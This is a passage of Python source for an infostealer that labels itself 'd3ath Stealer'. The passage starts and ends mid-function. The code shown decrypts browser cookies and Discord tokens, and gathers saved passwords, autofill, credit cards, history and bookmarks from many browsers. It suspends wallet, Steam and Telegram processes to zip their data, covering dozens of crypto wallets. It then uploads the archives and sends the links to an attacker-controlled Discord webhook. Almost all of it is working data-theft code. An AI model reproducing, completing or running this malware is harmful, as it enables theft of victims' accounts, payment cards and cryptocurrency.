        tmp = os.path.join(tempfile.gettempdir(), f"ffc_{random.randint(1000,9999)}.db")
        if not safe_copy_db(cookie_db, tmp):
            continue
        try:
            conn = sqlite3.connect(tmp)
            cursor = conn.cursor()
            cursor.execute("SELECT host, name, value FROM moz_cookies")
            rows = cursor.fetchall()
            cursor.close()
            conn.close()
        except Exception:
            continue
        finally:
            try:
                os.remove(tmp)
            except:
                pass

        for row in rows:
            try:
                host, name, enc_value = row[0], row[1], row[2]
                if not enc_value:
                    continue
                # Decrypt the value (stored as raw bytes, not base64)
                value = _firefox_decrypt_item(enc_value, master_key)
                if value:
                    # Keyword matching
                    for wa in keyword:
                        if not wa:
                            continue
                        old = wa
                        search_wa = wa
                        if "https" in wa:
                            try:
                                search_wa = wa.split('[')[1].split(']')[0]
                            except:
                                pass
                        if search_wa in host:
                            if old not in cookiWords:
                                cookiWords.append(old)
                    cookie_str = f"{host}\tTRUE\t/\tFALSE\t2597573456\t{name}\t{value}"
                    Cookies.append(cookie_str)
                    CookiCount += 1
            except Exception:
                continue

def GetDiscord(path, arg):
    import pythoncom
    pythoncom.CoInitialize()
    try:
        print("[DEBUG] GetDiscord ENTERED", flush=True)
        if not os.path.exists(path):
            print("[DEBUG] Discord folder does NOT exist", flush=True)
            return
        print("[DEBUG] Discord folder exists", flush=True)

        local_state_path = os.path.join(path, "Local State")
        if not os.path.exists(local_state_path):
            print("[DEBUG] Local State not found", flush=True)
            return
        print("[DEBUG] Local State found", flush=True)

        with open(local_state_path, 'r', encoding='utf-8') as f:
            local_state = loads(f.read())
        print("[DEBUG] Loaded Local State", flush=True)

        encrypted_key = local_state['os_crypt']['encrypted_key']
        print("[DEBUG] Got encrypted_key", flush=True)

        master_key = b64decode(encrypted_key)
        print("[DEBUG] Base64 decoded master key", flush=True)

        print("[DEBUG] Calling CryptUnprotectData...", flush=True)
        master_key = CryptUnprotectData(master_key[5:])
        print("[DEBUG] CryptUnprotectData returned", flush=True)

        if master_key is None:
            print("[DEBUG] Master key is None", flush=True)
            return

        pathC = os.path.join(path, arg)
        if not os.path.exists(pathC):
            print("[DEBUG] Leveldb folder does NOT exist", flush=True)
            return
        print("[DEBUG] Leveldb folder exists", flush=True)

        token_found = False
        for file in os.listdir(pathC):
            if file.endswith(".log") or file.endswith(".ldb"):
                file_path = os.path.join(pathC, file)
                print(f"[DEBUG] Scanning file: {file}", flush=True)
                try:
                    with open(file_path, 'r', errors='ignore') as f:
                        content = f.read()
                    matches = re.findall(r"dQw4w9WgXcQ:([A-Za-z0-9+\/=]+)", content)
                    if matches:
                        print(f"[DEBUG] Found {len(matches)} encrypted tokens in {file}", flush=True)
                        token_found = True
                        for enc_token in matches:
                            print(f"[DEBUG] Encrypted token (first 40 chars): {enc_token[:40]}...", flush=True)
                            try:
                                decoded_token = b64decode(enc_token)
                                # Strip a leading version byte if present
                                if len(decoded_token) > 1 and decoded_token[0] == 1:
                                    decoded_token = decoded_token[1:]
                                decrypted = DecryptValue(decoded_token, master_key)
                                if not decrypted:
                                    # Fallback: try direct AES‑GCM (some Discord builds)
                                    try:
                                        iv = decoded_token[3:15]
                                        ct = decoded_token[15:]
                                        cipher = AES.new(master_key, AES.MODE_GCM, iv)
                                        decrypted = cipher.decrypt_and_verify(ct[:-16], ct[-16:]).decode('utf-8', errors='ignore')
                                    except:
                                        pass
                                if decrypted:
                                    decrypted = decrypted.strip()
                                    print(f"[DEBUG] Decrypted token: {decrypted[:30]}...", flush=True)
                                    if checkToken(decrypted):
                                        if decrypted not in SENT_TOKENS:
                                            SENT_TOKENS.add(decrypted)
                                            uploadToken(decrypted, path)
                                            print(f"[DEBUG] Upload complete (unique)", flush=True)
                                        else:
                                            print(f"[DEBUG] Duplicate token skipped", flush=True)
                                    else:
                                        print(f"[DEBUG] Token validation FAILED", flush=True)
                                else:
                                    print(f"[DEBUG] Decryption returned None", flush=True)
                            except Exception as e:
                                print(f"[DEBUG] Token decryption error: {e}", flush=True)
                except Exception as e:
                    print(f"[DEBUG] Error reading {file}: {e}", flush=True)

        if not token_found:
            print(f"[DEBUG] No tokens found in any leveldb file", flush=True)
        print(f"[DEBUG] === GetDiscord END ===", flush=True)
    except Exception as e:
        print(f"[DEBUG] GetDiscord EXCEPTION: {e}", flush=True)
        import traceback
        traceback.print_exc()
    finally:
        pythoncom.CoUninitialize()

def GatherZips(paths1, paths2, paths3):
    thttht = []
    for patt in paths1:
        a = threading.Thread(target=ZipThings, args=[patt[0], patt[5], patt[1]])
        a.start()
        thttht.append(a)

    for patt in paths2:
        a = threading.Thread(target=ZipThings, args=[patt[0], patt[2], patt[1]])
        a.start()
        thttht.append(a)
    
    a = threading.Thread(target=ZipTelegram, args=[paths3[0], paths3[2], paths3[1]])
    a.start()
    thttht.append(a)

    for thread in thttht: 
        thread.join()
    global WalletsZip, GamingZip, OtherZip
      

    wal, ga, ot = "",'',''
    if not len(WalletsZip) == 0:
        wal = "  Wallets\n"
        for i in WalletsZip:
            wal += f"└─ [{i[0]}]({i[1]})\n"
    if not len(GamingZip) == 0: 
        ga = " Gaming:\n"
        for i in GamingZip:
            ga += f"└─ [{i[0]}]({i[1]})\n"
    if not len(OtherZip) == 0:
        ot = "  Apps\n"
        for i in OtherZip:
            ot += f"└─ [{i[0]}]({i[1]})\n"          
    headers = {   
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }

    data = {
        "content": globalInfo(),
        "embeds": [
            {
            "title": "d3ath Zips",
            "description": f"{wal}\n{ga}\n{ot}",
            "color": 2895667,
            "footer": {
                "text": "d3ath Stealer",
                "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&"
            }
            }
        ],
        "username": "d3ath Stealer",
        "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&",
        "attachments": []
    }
    
    try:
        r = requests.post(myhook, json=data, headers=headers, timeout=10)
        print(f"[DEBUG] d3ath Zips sent to webhook: {r.status_code}")
    except Exception as e:
        print(f"[DEBUG] d3ath Zips webhook error: {e}")

def ZipTelegram(path, arg, procc):
    global OtherZip
    pathC = path
    name = arg

    if not pathC or not arg:
        return

    pathC = os.path.normpath(pathC)
    if not os.path.exists(pathC):
        return

    suspended_pids = suspend_process(procc)

    try:
        CRITICAL_FILES = [
            "key_datas",
            "D877F783D5D3EF8C",
            "D877F783D5D3EF8C0",
            "D877F783D5D3EF8C1",
            "maps",
        ]

        temp_extract = os.path.join(temp, f"telegram_{random.randint(1000,9999)}")
        os.makedirs(temp_extract, exist_ok=True)

        files_copied = 0
        for file in os.listdir(pathC):
            if file in ['working', 'dumps', 'user_data', 'webview', 'tdummy']:
                continue

            if file in CRITICAL_FILES or file.startswith("D877F783D5D3EF8C") or file.endswith(".json"):
                src = os.path.join(pathC, file)
                dst = os.path.join(temp_extract, file)
                try:
                    if os.path.isfile(src):
                        if os.path.getsize(src) > 100 * 1024 * 1024:
                            continue
                        shutil.copy2(src, dst)
                        files_copied += 1
                    elif os.path.isdir(src):
                        total_size = sum(os.path.getsize(os.path.join(dirpath, filename))
                                       for dirpath, _, filenames in os.walk(src)
                                       for filename in filenames)
                        if total_size > 100 * 1024 * 1024:
                            continue
                        shutil.copytree(src, dst, dirs_exist_ok=True)
                        files_copied += 1
                except Exception as e:
                    print(f"[DEBUG] Failed to copy {file}: {e}")

        resume_processes(suspended_pids)

        if files_copied == 0:
            shutil.rmtree(temp_extract, ignore_errors=True)
            return

        zip_path = os.path.join(pathC, f"{name}.zip")
        with ZipFile(zip_path, "w") as zf:
            for root, dirs, files in os.walk(temp_extract):
                for file in files:
                    full_path = os.path.join(root, file)
                    arcname = os.path.relpath(full_path, temp_extract)
                    zf.write(full_path, arcname)

        if not os.path.exists(zip_path) or os.path.getsize(zip_path) == 0:
            shutil.rmtree(temp_extract, ignore_errors=True)
            return

        link = None
        for attempt in range(3):
            try:
                link = uploadToAnonfiles(zip_path)
                if link:
                    break
            except:
                time.sleep(2)

        if link:
            OtherZip.append([arg, link])

        os.remove(zip_path)
        shutil.rmtree(temp_extract, ignore_errors=True)

    except Exception as e:
        print(f"[DEBUG] ZipTelegram error: {e}")
        resume_processes(suspended_pids)
        try:
            if 'temp_extract' in locals():
                shutil.rmtree(temp_extract, ignore_errors=True)
            if 'zip_path' in locals() and os.path.exists(zip_path):
                os.remove(zip_path)
        except:
            pass


def ZipThings(path, arg, procc):
    global WalletsZip, GamingZip, OtherZip
    pathC = path
    name = arg

    # Wallet extensions dictionary (unchanged)
    wallet_extensions = {
        "nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
        "fhbohimaelbohpjbbldcngcnpndpggko": "Ledger",
        "fnfhdkjmplpckaojgdcmmjilgbkejgbc": "Trust_Wallet",
        "dcgjfdamldcflhbbglbemkkklonkhjgg": "Atomic_Wallet",
        "cjmkndjhnagcfpgiennckchnjngmanfn": "Exodus",
        "fnnegphlobjdpkhecapkijjdkgcjhkib": "MyEtherWallet",
        "hifpfgcbdlabfmegnjcfacgbejgndadl": "Jaxx_Liberty",
        "hpglobgafijehhkgomjbpbijaognppaa": "Coinomi",
        "blpnfgmkglejkjdpdnkfbekjiglcnjgc": "Guarda",
        "ajlifjmcdphnjaagmkcbmedpboojcfna": "Infinity_Wallet",
        "bcjhnccckdbkdbaijnnhgecndnngdcko": "MathWallet",
        "fhbkkepjlhjgjjgoebijcfllagjobdgm": "BitPay",
        "ffnlkkdlkdfjgmedibgadijcfppcdmep": "Ronin_Wallet",
        "acmacodkjbdgmoleeboltdjednkdnhgk": "Sushi_Wallet",
        "cifmbcfokiohfpeomajdjcbfcbbnipem": "XDEFI_Wallet",
        "odbfpeeihdkbihmopkbjmoonfanlbfcl": "Binance_Chain_Wallet",
        "nlbmnnjcnlfkocbdcnhhlnkngijdpnph": "Coin98_Wallet",
        "mcbhlocdhnbflnldgenhlobahepbnlgk": "Phantom_Wallet",
        "cjaiobdlmofjcnminpdjebgpggkdedod": "Terra_Station",
        "fcmlldobclndeclofahdgpmgaidanjoe": "Kardia_Wallet",
        "hnbdhpilcpkflgejfcgkpbefoeifgfjj": "Nami_Wallet",
        "kpdhopkbpjnmmgfckjgcfhehdhacfope": "Eternity_Wallet",
        "dlnmhmnjbmecfpmjachmhladgflhjhjg": "Liquality_Wallet",
        "pdlmngghnelkfnbmenokpmmkhehafgpd": "SmartPay_Wallet",
        "bhhhlbepdkneagmbohncnlnfbdcgkbbk": "Atomic_Wallet",
        "dmeagfbijijglddkchfcmobhjdggdimm": "Tezoro_Wallet",
        "ojpplocmlhiefoagloabojbnpmjhpjkg": "Guild_Wallet",
        "gcjeldhcfadblffdfagpalkhhgkebnne": "Torus_Wallet",
        "kmcfhfpkmjcpdlmlfjgcljefceomajhp": "Onto_Wallet",
        "gpdjoeggbbmdekgfjbheblhklonmhhbi": "Spatium_Wallet",
        "dckjapnabgeccdkhdlpafhbmgpgfnlfg": "Bybit_Wallet",
        "hjbljnpfddlaecnoiklmpkdeobijbcln": "SafePal_Wallet",
        "hjoiefjagpobcibojnmnhmehodkkapfg": "CoinBase_Wallet",
        "lgmpcpgnpngjgelokpeajgokbnldmghh": "Terra_Station",
        "hnnkjmllhndgfdlgbmlgegkemmjdnfkh": "Huobi_Wallet"
    }

    # Determine if this is a wallet extension
    wallet_detected = False
    for ext_id, wallet_name in wallet_extensions.items():
        if ext_id in arg:
            try:
                browser = path.split("\\")[4].split("/")[1].replace(' ', '')
                name = f"{wallet_name}_{browser}"
                pathC = os.path.join(path, arg)
                wallet_detected = True
                break
            except IndexError:
                name = f"{wallet_name}_unknown"
                pathC = os.path.join(path, arg)
                wallet_detected = True
                break

    # ----- Handle wildcard paths (e.g., Steam sentry) -----
    if '*' in pathC:
        import glob
        files_to_zip = glob.glob(pathC)
        if not files_to_zip:
            return
        # Create a temp directory, copy matched files there
        temp_extract = os.path.join(temp, f"steam_sentry_{random.randint(1000,9999)}")
        os.makedirs(temp_extract, exist_ok=True)
        for f in files_to_zip:
            shutil.copy2(f, temp_extract)
        pathC = temp_extract
        name = "Steam_Sentry"

    if not os.path.exists(pathC):
        return

    # ----- Silent suspension instead of taskkill -----
    suspended_pids = suspend_process(procc)

    try:
        # Determine final zip name
        if "Wallet" in arg or "NationsGlory" in arg or wallet_detected:
            try:
                browser = path.split("\\")[4].split("/")[1].replace(' ', '')
                name = f"{browser}"
            except IndexError:
                name = "unknown_browser"
        elif "Steam" in arg:
            loginusers_path = os.path.join(pathC, "loginusers.vdf")
            if not os.path.isfile(loginusers_path):
                resume_processes(suspended_pids)
                return
            try:
                with open(loginusers_path, "r", encoding="utf8") as f:
                    data = f.read()
                if 'RememberPassword"\t\t"1"' not in data:
                    resume_processes(suspended_pids)
                    return
                name = arg
            except Exception as e:
                print(f"[DEBUG] Failed to read Steam loginusers.vdf: {e}")
                resume_processes(suspended_pids)
                return

        # Create a temporary folder for selective extraction
        temp_extract = os.path.join(temp, f"zipthings_{random.randint(1000,9999)}")
        os.makedirs(temp_extract, exist_ok=True)

        target_extensions = ['.dat', '.wallet', '.db', '.ldb', '.log', '.conf', '.vdf', '.json']
        files_copied = 0

        for root, dirs, files in os.walk(pathC):
            dirs[:] = [d for d in dirs if d not in ['Cache', 'Code Cache', 'GPUCache', 'logs', 'dumps']]
            for file in files:
                if any(file.endswith(ext) for ext in target_extensions):
                    full_path = os.path.join(root, file)
                    try:
                        if os.path.getsize(full_path) > 50 * 1024 * 1024:
                            continue
                    except:
                        continue

                    rel_path = os.path.relpath(full_path, pathC)
                    dst = os.path.join(temp_extract, rel_path)
                    os.makedirs(os.path.dirname(dst), exist_ok=True)
                    try:
                        shutil.copy2(full_path, dst)
                        files_copied += 1
                    except Exception as e:
                        print(f"[DEBUG] Failed to copy {file}: {e}")

        resume_processes(suspended_pids)

        if files_copied == 0:
            shutil.rmtree(temp_extract, ignore_errors=True)
            return

        zip_path = os.path.join(pathC, f"{name}.zip")
        try:
            with ZipFile(zip_path, "w") as zf:
                for root, dirs, files in os.walk(temp_extract):
                    for file in files:
                        full_path = os.path.join(root, file)
                        arcname = os.path.relpath(full_path, temp_extract)
                        zf.write(full_path, arcname)

            if not os.path.exists(zip_path) or os.path.getsize(zip_path) == 0:
                shutil.rmtree(temp_extract, ignore_errors=True)
                return
        except Exception as e:
            print(f"[DEBUG] Failed to create zip file: {e}")
            shutil.rmtree(temp_extract, ignore_errors=True)
            return

        # Upload with retry
        link = None
        max_retries = 3
        for attempt in range(max_retries):
            try:
                link = uploadToAnonfiles(zip_path)
                if link:
                    break
            except Exception as e:
                print(f"[DEBUG] Upload attempt {attempt+1} failed: {e}")
                if attempt < max_retries - 1:
                    time.sleep(2)

        if link:
            if "Wallet" in arg or wallet_detected:
                WalletsZip.append([name, link])
            elif "NationsGlory" in name or "Steam" in name or "RiotCli" in name:
                GamingZip.append([name, link])
            else:
                OtherZip.append([name, link])

        # Cleanup
        try:
            os.remove(zip_path)
        except Exception as e:
            print(f"[DEBUG] Failed to remove zip file: {e}")
        try:
            shutil.rmtree(temp_extract, ignore_errors=True)
        except Exception as e:
            print(f"[DEBUG] Failed to remove temp directory: {e}")

    except Exception as e:
        print(f"[DEBUG] Error in ZipThings: {e}")
        try:
            resume_processes(suspended_pids)
        except:
            pass

def GatherAll():
    browserPaths = [
    [os.path.join(roaming, "Opera Software", "Opera GX Stable"),               "opera.exe",    os.path.join("Local Storage", "leveldb"),        os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(roaming, "Opera Software", "Opera Stable"),                  "opera.exe",    os.path.join("Local Storage", "leveldb"),        os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(roaming, "Opera Software", "Opera Neon", "User Data", "Default"), "opera.exe",    os.path.join("Local Storage", "leveldb"),        ".",                         os.path.join("Network"),                os.path.join("Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(local, "Google", "Chrome", "User Data"),                     "chrome.exe",   os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(local, "Google", "Chrome SxS", "User Data"),                 "chrome.exe",   os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(local, "BraveSoftware", "Brave-Browser", "User Data"),       "brave.exe",    os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(local, "Yandex", "YandexBrowser", "User Data"),              "yandex.exe",   os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("HougaBouga", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    [os.path.join(local, "Microsoft", "Edge", "User Data"),                    "edge.exe",     os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    # Add Chromium
    [os.path.join(local, "Chromium", "User Data"),                             "chrome.exe",   os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
    # Add Vivaldi
    [os.path.join(local, "Vivaldi", "User Data"),                              "vivaldi.exe",  os.path.join("Default", "Local Storage", "leveldb"),  os.path.join("Default"),    os.path.join("Default", "Network"),     os.path.join("Default", "Local Extension Settings", "nkbihfbeogaeaoehlefnkodbefgpgknn")],
]

    discordPaths = [
    [os.path.join(roaming, "Discord"),           os.path.join("Local Storage", "leveldb")],
    [os.path.join(roaming, "Lightcord"),         os.path.join("Local Storage", "leveldb")],
    [os.path.join(roaming, "discordcanary"),     os.path.join("Local Storage", "leveldb")],
    [os.path.join(roaming, "discordptb"),        os.path.join("Local Storage", "leveldb")],
]

    PathsToZip = [
        [os.path.join(roaming, "atomic", "Local Storage", "leveldb"), "Atomic Wallet.exe", "Wallet"],
        [os.path.join(roaming, "Exodus", "exodus.wallet"), "Exodus.exe", "Wallet"],
        [os.path.join(roaming, "TrustWallet"), "TrustWallet.exe", "Wallet"],
        [os.path.join(roaming, "MetaMask"), "MetaMask.exe", "Wallet"],
        [os.path.join(local, "Coinomi"), "Coinomi.exe", "Wallet"],
        [os.path.join(roaming, "Ledger Live"), "Ledger Live.exe", "Wallet"],
        [os.path.join(roaming, "Trezor Bridge"), "Trezor.exe", "Wallet"],
        [os.path.join(roaming, "Electrum"), "electrum.exe", "Wallet"],
        [os.path.join(roaming, "Zcash"), "zcash-wallet.exe", "Wallet"],
        [os.path.join(roaming, "Monero"), "monero-wallet-gui.exe", "Wallet"],
        [os.path.join(roaming, "Dash"), "dash-qt.exe", "Wallet"],
        [os.path.join(roaming, "Litecoin"), "litecoin-qt.exe", "Wallet"],
        [os.path.join(roaming, "Ethereum"), "ethereum.exe", "Wallet"],
        [os.path.join(roaming, "Bitcoin"), "bitcoin-qt.exe", "Wallet"],
        [os.path.join(roaming, "Ripple"), "ripple.exe", "Wallet"],
        [os.path.join(roaming, "Cardano"), "cardano.exe", "Wallet"],
        [os.path.join(roaming, "Polkadot"), "polkadot.exe", "Wallet"],
        [os.path.join(roaming, "Solana"), "solana.exe", "Wallet"],
        [os.path.join(roaming, "Binance"), "binance.exe", "Wallet"],
        [os.path.join(roaming, "Coinbase"), "Coinbase.exe", "Wallet"],
        [os.path.join(roaming, "Kraken"), "kraken.exe", "Wallet"],
        [os.path.join(roaming, "Bittrex"), "bittrex.exe", "Wallet"],
        [os.path.join(roaming, "KuCoin"), "KuCoin.exe", "Wallet"],
        [os.path.join(roaming, "Huobi"), "Huobi.exe", "Wallet"],
        [os.path.join(roaming, "OKEx"), "okex.exe", "Wallet"],
        [os.path.join(roaming, "Bybit"), "bybit.exe", "Wallet"],
        [os.path.join(roaming, "Bitfinex"), "bitfinex.exe", "Wallet"],
        [os.path.join(roaming, "Bitstamp"), "bitstamp.exe", "Wallet"],
        [os.path.join(roaming, "Gemini"), "gemini.exe", "Wallet"],
        [os.path.join(roaming, "Crypto.com"), "crypto.com.exe", "Wallet"],
        [os.path.join(roaming, "FTX"), "FTX.exe", "Wallet"],
        [os.path.join(roaming, "Gate.io"), "gate.io.exe", "Wallet"],
        [os.path.join(roaming, "Hotbit"), "hotbit.exe", "Wallet"],
        [os.path.join(roaming, "Dogecoin"), "dogecoin-qt.exe", "Wallet"],
        [os.path.join(roaming, "BitcoinCore"), "bitcoin-qt.exe", "Wallet"],
        [os.path.join(roaming, "Electrum", "wallets"), "electrum.exe", "Wallet"],
        [os.path.join(roaming, "Wasabi Wallet"), "wassabee.exe", "Wallet"],
        [os.path.join(roaming, "Sparrow"), "sparrow.exe", "Wallet"],
        [os.path.join(roaming, "Armory"), "armoryqt.exe", "Wallet"],
        [os.path.join(roaming, "MyEtherWallet"), "MyEtherWallet.exe", "Wallet"],
        [os.path.join(roaming, "Jaxx"), "jaxx.exe", "Wallet"],
        [os.path.join(roaming, "Guarda"), "guarda.exe", "Wallet"],
        [os.path.join(roaming, "Infinity"), "infinity.exe", "Wallet"],
        [os.path.join(roaming, "MathWallet"), "MathWallet.exe", "Wallet"],
        [os.path.join(roaming, "BitPay"), "BitPay.exe", "Wallet"],
        [os.path.join(roaming, "Ronin"), "Ronin.exe", "Wallet"],
        [os.path.join(roaming, "XDEFI"), "XDEFI.exe", "Wallet"],
        [os.path.join(roaming, "Coin98"), "Coin98.exe", "Wallet"],
        [os.path.join(roaming, "Terra"), "Terra.exe", "Wallet"],
        [os.path.join(roaming, "Nami"), "Nami.exe", "Wallet"],
        [os.path.join(roaming, "Eternity"), "Eternity.exe", "Wallet"],
        [os.path.join(roaming, "Liquality"), "Liquality.exe", "Wallet"],
        [os.path.join(roaming, "SmartPay"), "SmartPay.exe", "Wallet"],
        [os.path.join(roaming, "Tezoro"), "Tezoro.exe", "Wallet"],
        [os.path.join(roaming, "Guild"), "Guild.exe", "Wallet"],
        [os.path.join(roaming, "Torus"), "Torus.exe", "Wallet"],
        [os.path.join(roaming, "Onto"), "Onto.exe", "Wallet"],
        [os.path.join(roaming, "Spatium"), "Spatium.exe", "Wallet"],
        [os.path.join(roaming, "SafePal"), "SafePal.exe", "Wallet"],
        [os.path.join(roaming, "Steam", "ssfn*"), "steam.exe", "Gaming"],
    ]
    Telegram = [os.path.join(roaming, "Telegram Desktop", "tdata"), 'telegram.exe', "Telegram"]

    # ---------- SEQUENTIAL BROWSER EXTRACTION (NO THREADS) ----------
    print("[DEBUG] Starting sequential browser data extraction...", flush=True)
    browser_names = {
        "chrome.exe": "Chrome",
        "brave.exe": "Brave",
        "edge.exe": "Edge",
        "opera.exe": "Opera",
        "vivaldi.exe": "Vivaldi",
        "yandex.exe": "Yandex",
    }
    for patt in browserPaths:
        if not os.path.exists(patt[0]):
            continue
        exe = patt[1]
        browser = browser_names.get(exe, exe.replace('.exe','').capitalize())
        try:
            getToken(patt[0], patt[2])
            getPassw(patt[0], patt[3], browser)
            getCookie(patt[0], patt[4], browser)
            getAutofill(patt[0], patt[3], browser)
            getCreditCards(patt[0], patt[3], None, browser)
            getHistory(patt[0], patt[3], None, browser)
            getBookmarks(patt[0], patt[3], browser)
        except Exception as e:
            print(f"[DEBUG] Error processing browser {patt[0]}: {e}", flush=True)
        
    # ---------- SEQUENTIAL DISCORD EXTRACTION ----------
    print("[DEBUG] Starting sequential Discord extraction...", flush=True)
    for patt in discordPaths:
        if os.path.exists(patt[0]):
            try:
                GetDiscord(patt[0], patt[1])
            except Exception as e:
                print(f"[DEBUG] Error processing Discord {patt[0]}: {e}", flush=True)
    # ---------- FIREFOX EXTRACTION ----------
    print("[DEBUG] Starting Firefox extraction...", flush=True)
    get_firefox_passwords()
    get_firefox_cookies()   



    # ---------- ZIP GATHERING (THREADED, SAFE) ----------
    print("[DEBUG] Starting ZIP gatherer thread...", flush=True)
    zip_thread = threading.Thread(target=GatherZips, args=[browserPaths, PathsToZip, Telegram])
    zip_thread.start()

    # ---------- COLLECT FILES AND UPLOAD ----------
    # Wait for ZIP thread to finish
    zip_thread.join()

    files_to_upload = []
    for file in ["wppassw.txt", "wpcook.txt", "wpautofill.txt", "wpcc.txt", "wphistory.txt", "wpbookmarks.txt"]:
        filepath = os.path.join(temp, file)
        if os.path.exists(filepath):
            files_to_upload.append((filepath, file))
        else:
            print(f"[DEBUG] File does not exist: {filepath}")

    for zip_name in ["Wallets.zip", "Gaming.zip", "Telegram.zip"]:
        zip_path = os.path.join(temp, zip_name)
        if os.path.exists(zip_path):
            files_to_upload.append((zip_path, zip_name))

    if files_to_upload:
        with ThreadPoolExecutor(max_workers=4) as executor:
            future_to_file = {executor.submit(uploadToAnonfiles, fp): (fp, fn) for fp, fn in files_to_upload}
            for future in as_completed(future_to_file):
                fp, fn = future_to_file[future]
                try:
                    link = future.result()
                    print(f"[DEBUG] Upload result for {fn}: {link}")
                    if link:
                        if "passw" in fn:
                            upload("wppassw", link)
                        elif "cook" in fn:
                            upload("wpcook", link)
                        elif "autofill" in fn:
                            upload_autofill(link)
                        elif "cc" in fn:
                            upload_cc(link)
                        elif "history" in fn:
                            upload_history(link)
                        elif "bookmarks" in fn:
                            upload_bookmarks(link)
                        elif fn.endswith(".zip"):
                            pass
                    else:
                        print(f"[DEBUG] Upload failed for {fn}")
                except Exception as e:
                    print(f"[DEBUG] Upload exception for {fn}: {e}")
            
        

def upload_cc(link):
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    
    data = {
        "content": f'{globalInfo()}',
        "embeds": [
            {
                "title": "d3ath | Credit Card Stealer",
                "description": f"**Data:**\n💳 **{CCCount}** Credit Cards Found\n📁 [d3athCards.txt]({link})",
                "color": 16711680,
                "footer": {
                    "text": "d3ath Stealer",
                    "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
                }
            }
        ],
        "username": "d3ath Stealer",
        "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
    }
    
    try:
        requests.post(myhook, json=data, headers=headers, timeout=10)
        print(f"[DEBUG] cc sent to webhook")
    except Exception as e:
        print(f"[DEBUG] cc webhook error: {e}")

def upload_history(link):
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    
    data = {
        "content": f'{globalInfo()}',
        "embeds": [
            {
                "title": "d3ath | History Stealer",
                "description": f"**Data:**\n📜 **{HistoryCount}** History Entries Found\n📁 [d3athHistory.txt]({link})",
                "color": 0xFFA500,
                "footer": {
                    "text": "d3ath Stealer",
                    "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
                }
            }
        ],
        "username": "d3ath Stealer",
        "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
    }
    
    try:
        requests.post(myhook, json=data, headers=headers, timeout=10)
        print(f"[DEBUG] history sent to webhook")
    except Exception as e:
        print(f"[DEBUG] history webhook error: {e}")

def upload_bookmarks(link):
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    
    data = {
        "content": f'{globalInfo()}',
        "embeds": [
            {
                "title": "d3ath | Bookmarks Stealer",
                "description": f"**Data:**\n🔖 **{BookmarkCount}** Bookmarks Found\n📁 [d3athBookmarks.txt]({link})",
                "color": 0xFFD700,
                "footer": {
                    "text": "d3ath Stealer",
                    "icon_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
                }
            }
        ],
        "username": "d3ath Stealer",
        "avatar_url": "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png"
    }
    
    try:
        requests.post(myhook, json=data, headers=headers, timeout=10)
        print(f"[DEBUG] bookmarks sent to webhook")
    except Exception as e:
        print(f"[DEBUG] bookmarks webhook error: {e}")

def getBookmarks(path, arg, browser_name="Unknown"):
    global Bookmarks, BookmarkCount
    if not os.path.exists(path): return
    pathC = os.path.join(path, arg, "Bookmarks")
    if not os.path.exists(pathC): return
    if os.stat(pathC).st_size == 0: return
    try:
        with open(pathC, 'r', encoding='utf-8') as f:
            data = loads(f.read())
        def extract_bookmarks(node, folder="Root"):
            if node.get('type') == 'url':
                entry = f"[{browser_name}] [{folder}] {node['name']} | {node['url']}"
                Bookmarks.append(entry)
                return 1
            elif node.get('type') == 'folder':
                count = 0
                for child in node.get('children', []):
                    count += extract_bookmarks(child, node['name'])
                return count
            return 0
        if 'roots' in data:
            if 'bookmark_bar' in data['roots']:
